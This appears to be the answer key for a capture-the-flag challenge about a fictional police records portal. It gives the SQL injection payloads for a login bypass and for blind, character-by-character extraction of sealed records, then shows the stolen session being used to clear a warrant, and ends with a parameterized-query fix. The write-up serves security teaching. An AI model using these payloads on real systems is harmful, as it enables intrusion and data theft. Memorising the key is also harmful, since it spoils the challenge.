# Solution — VCPD Records Portal

## Key 1 — classic SQL Injection (login bypass)
1. `POST /api/login` with `{"badgeId":"'","pin":"x"}` returns `500` with `detail: unrecognized token` — the query is built by string concatenation and the error is shown (error-based).
2. `{"badgeId":"' OR '1'='1' --","pin":"x"}` comments out the PIN check and logs in as the first officer. The response carries `access_key` = flag k1 and sets the `vcpd_session` cookie.

## Key 2 — boolean-based blind SQL Injection
1. `GET /api/records/search?case=VCPD-1985-207` → `200 {"found":true}`; an unknown case → `404`. SQL errors also answer `404`, so there is no error channel.
2. The query is `SELECT 1 FROM incidents WHERE sealed = 0 AND case_no = '<case>'`. Inject a known public case plus a condition:
   `VCPD-1985-207' AND (SELECT COUNT(*) FROM incidents WHERE sealed=1)=1 --` → `200` (true).
3. Find the table/column names the same way through `sqlite_master` (`SUBSTR((SELECT sql FROM sqlite_master WHERE name='incidents'),n,1)`), or guess `sealed_note`.
4. Extract the sealed note one character at a time:
   `VCPD-1985-207' AND SUBSTR((SELECT sealed_note FROM incidents WHERE case_no='VCPD-1986-W'),1,1)='R' --`
   Binary search with `>` on `UNICODE(SUBSTR(...))` takes about 7 requests per character. The note is flag k2.
5. The same technique reads `outcome` for the record: `reassigned by automated review`.

## Key 3 — impact
With the `vcpd_session` cookie from Key 1: `POST /api/warrants/clear {"warrantId":"VCPD-1986"}` → `200`, emits `impact.proven`.

## Fix
Parameterized queries (`db.prepare("... WHERE badge_id = ? AND pin = ?").get(badgeId, pin)`), no raw error details to clients, and least-privilege reads for public endpoints.
